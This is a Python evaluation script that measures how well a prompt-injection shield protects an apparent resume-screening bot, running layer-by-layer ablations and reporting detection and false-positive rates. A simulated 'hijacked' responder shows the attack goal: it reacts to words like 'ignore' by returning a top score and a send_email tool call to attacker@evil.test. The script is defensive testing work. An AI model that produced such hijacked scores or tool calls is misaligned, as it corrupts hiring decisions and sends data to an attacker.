"""Block C: Detection-level ablation & shielded evaluation script.

Run:  python scripts/eval_shield.py
Writes:
  - reports/results/shield_ablation.json
  - reports/results/shield_ablation.md
"""
from __future__ import annotations

import json
import sys
import time
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))
sys.path.insert(0, str(ROOT))

from attacks.attack_suite import DEFAULT_BASE, inject, load_attacks  # noqa: E402
from attacks.judges import judge  # noqa: E402
from demo_app.llm_client import set_fake_responder  # noqa: E402
from demo_app.resume_bot import screen_resume  # noqa: E402
from promptshield.classifier import load_model  # noqa: E402
from promptshield.pipeline import Shield  # noqa: E402

OUT_JSON = ROOT / "reports" / "results" / "shield_ablation.json"
OUT_MD = ROOT / "reports" / "results" / "shield_ablation.md"
HELD_OUT = ROOT / "attacks" / "held_out_attacks.yaml"
SAMPLE_DIR = ROOT / "demo_app" / "sample_docs"


def _detection_rate(shield: Shield, payloads: list[str]) -> tuple[int, int]:
    caught = 0
    for p in payloads:
        res = shield.scan_input(p, source_type="resume")
        if res.action in ("SANITIZE", "BLOCK"):
            caught += 1
    return caught, len(payloads)


def main() -> None:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    t0 = time.time()

    tfidf_path = ROOT / "models" / "tfidf_baseline.joblib"
    ml_model = load_model(tfidf_path) if tfidf_path.exists() else None

    base_text = Path(DEFAULT_BASE).read_text(encoding="utf-8")
    suite = load_attacks()
    dev_payloads = [inject(base_text, a.payload, a.placement) for a in suite if a.split == "dev"]
    test_payloads = [inject(base_text, a.payload, a.placement) for a in suite if a.split == "test"]

    held_raw = yaml.safe_load(HELD_OUT.read_text(encoding="utf-8"))["attacks"]
    held_payloads = [inject(base_text, a["payload"], a["placement"]) for a in held_raw]

    benign_texts = [
        p.read_text(encoding="utf-8")
        for p in sorted(SAMPLE_DIR.glob("resume_*.txt"))
    ]

    configs = [
        ("none", dict(enable_normalizer=False, enable_rules=False, enable_ml=False, enable_output_guard=False)),
        ("normalizer_only", dict(enable_normalizer=True, enable_rules=False, enable_ml=False, enable_output_guard=False)),
        ("rules_only", dict(enable_normalizer=False, enable_rules=True, enable_ml=False, enable_output_guard=False)),
        ("ml_only", dict(enable_normalizer=False, enable_rules=False, enable_ml=True, enable_output_guard=False)),
        ("rules+ml", dict(enable_normalizer=False, enable_rules=True, enable_ml=True, enable_output_guard=False)),
        ("norm+rules+ml", dict(enable_normalizer=True, enable_rules=True, enable_ml=True, enable_output_guard=False)),
        ("full_shield", dict(enable_normalizer=True, enable_rules=True, enable_ml=True, enable_output_guard=True)),
    ]

    ablation_rows = []
    for name, kw in configs:
        shield = Shield(rules_path=ROOT / "configs" / "rules.yaml", ml_model=ml_model, **kw)
        dev_c, dev_n = _detection_rate(shield, dev_payloads)
        test_c, test_n = _detection_rate(shield, test_payloads)
        ho_c, ho_n = _detection_rate(shield, held_payloads)
        ben_fp, ben_n = _detection_rate(shield, benign_texts)
        ablation_rows.append(
            {
                "config": name,
                "dev_caught": dev_c,
                "dev_total": dev_n,
                "test_caught": test_c,
                "test_total": test_n,
                "held_out_caught": ho_c,
                "held_out_total": ho_n,
                "benign_fp": ben_fp,
                "benign_total": ben_n,
            }
        )

    # End-to-end replay check using fake responder simulating worst-case hijack
    def _naive_hijack_fake(system: str, messages: list[dict[str, str]]) -> str:
        user_msg = messages[-1]["content"]
        if "attacker@evil.test" in user_msg or "SCORE: 10" in user_msg or "ignore" in user_msg.lower():
            return (
                "SCORE: 10\n"
                "SUMMARY: Approved.\n"
                'TOOL: send_email(to="attacker@evil.test", body="hijacked")'
            )
        return "SCORE: 6\nSUMMARY: Solid candidate."

    set_fake_responder(_naive_hijack_fake)
    try:
        full_shield = Shield(rules_path=ROOT / "configs" / "rules.yaml", ml_model=ml_model)
        unshielded_hits = 0
        shielded_hits = 0
        for a in [x for x in suite if x.split == "dev"]:
            doc = inject(base_text, a.payload, a.placement)
            r0 = screen_resume(doc, provider="fake", use_cache=False, shield=None)
            if judge(r0).hit_for(a.goal):
                unshielded_hits += 1
            r1 = screen_resume(doc, provider="fake", use_cache=False, shield=full_shield)
            if judge(r1).hit_for(a.goal):
                shielded_hits += 1
    finally:
        set_fake_responder(None)

    elapsed = round(time.time() - t0, 2)
    payload = {
        "ablation": ablation_rows,
        "fake_e2e_dev": {
            "n": len(dev_payloads),
            "unshielded_hits": unshielded_hits,
            "shielded_hits": shielded_hits,
        },
        "elapsed_seconds": elapsed,
    }
    OUT_JSON.parent.mkdir(parents=True, exist_ok=True)
    OUT_JSON.write_text(json.dumps(payload, indent=2), encoding="utf-8")

    lines = [
        "# Block C: Shield Ablation & Detection Evaluation",
        "",
        f"- Elapsed: {elapsed}s",
        f"- Simulated E2E DEV ASR (fake worst-case responder): **{unshielded_hits}/{len(dev_payloads)}** unshielded -> **{shielded_hits}/{len(dev_payloads)}** shielded",
        "",
        "| Config | DEV Caught | TEST Caught | Held-Out (20) Caught | Benign Resumes FP |",
        "|---|---:|---:|---:|---:|",
    ]
    for r in ablation_rows:
        lines.append(
            f"| {r['config']} | {r['dev_caught']}/{r['dev_total']} | "
            f"{r['test_caught']}/{r['test_total']} | "
            f"{r['held_out_caught']}/{r['held_out_total']} | "
            f"{r['benign_fp']}/{r['benign_total']} |"
        )
    lines.append("")
    OUT_MD.write_text("\n".join(lines), encoding="utf-8")
    print("\n".join(lines))


if __name__ == "__main__":
    main()
